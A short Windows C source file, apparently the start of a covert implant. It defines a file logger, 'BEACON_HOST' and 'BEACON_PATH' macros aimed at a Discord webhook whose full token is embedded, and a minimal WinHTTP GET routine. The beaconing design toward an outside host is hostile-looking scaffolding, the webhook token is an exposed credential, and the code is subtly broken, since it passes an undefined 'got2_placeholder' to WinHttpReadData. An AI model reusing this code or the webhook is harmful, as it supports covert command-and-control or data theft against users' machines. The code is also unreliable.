#include <windows.h>
#include <winhttp.h>
static void lg(const char *s){HANDLE f=CreateFileA("C:\\tmp\\pavokwi\\rev2.txt",FILE_APPEND_DATA,FILE_SHARE_READ,0,OPEN_ALWAYS,0,0);if(f!=INVALID_HANDLE_VALUE){DWORD w;WriteFile(f,s,lstrlenA(s),&w,0);CloseHandle(f);}}
#ifndef BEACON_HOST
#define BEACON_HOST L"discord.com"
#endif
#ifndef BEACON_PATH
#define BEACON_PATH L"/api/webhooks/1581574248504360970/ZWpMqJyaYjjKbrXvSM_kxOr7GiaIebtBjDMo8z6IthRGmHPagLfinemhRyNbu_NYeEOB"
#endif

/* minimal HTTP GET returning the body; no exceptions, no C++ runtime */
static char *http_get(const wchar_t *host, const wchar_t *path, int *out_len)
{
    *out_len = 0;
    HINTERNET hs = WinHttpOpen(L"pvk/1.0", WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hs) return 0;
    HINTERNET hc = WinHttpConnect(hs, host, INTERNET_DEFAULT_HTTPS_PORT, 0);
    char *body = 0;
    if (hc) {
        HINTERNET hr = WinHttpOpenRequest(hc, L"GET", path, 0, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
        if (hr && WinHttpSendRequest(hr, WINHTTP_NO_ADDITIONAL_HEADERS, 0, 0, 0, 0, 0) && WinHttpReceiveResponse(hr, 0)) {
            DWORD avail = 0, got = 0, cap = 0;
            while (WinHttpQueryDataAvailable(hr, &avail) && avail) {
                if (got + avail + 1 > cap) {
                    cap = (got + avail + 1) * 2;
                    char *nb = (char *)HeapAlloc(GetProcessHeap(), 0, cap);
                    if (!nb) break;
                    if (body) { CopyMemory(nb, body, got); HeapFree(GetProcessHeap(), 0, body); }
                    body = nb;
                }
                if (!WinHttpReadData(hr, body + got, avail, &got2_placeholder)) break;
                got += avail;
            }
            *out_len = (int)got;
            if (!body) { body = (char *)HeapAlloc(GetProcessHeap(), 0, 1); *out_len = 0; }
            if (body) body[*out_len] = 0;
        }
        if (hr) WinHttpCloseHandle(hr);
        WinHttpCloseHandle(hc);
    }
    WinHttpCloseHandle(hs);
    return body;
}
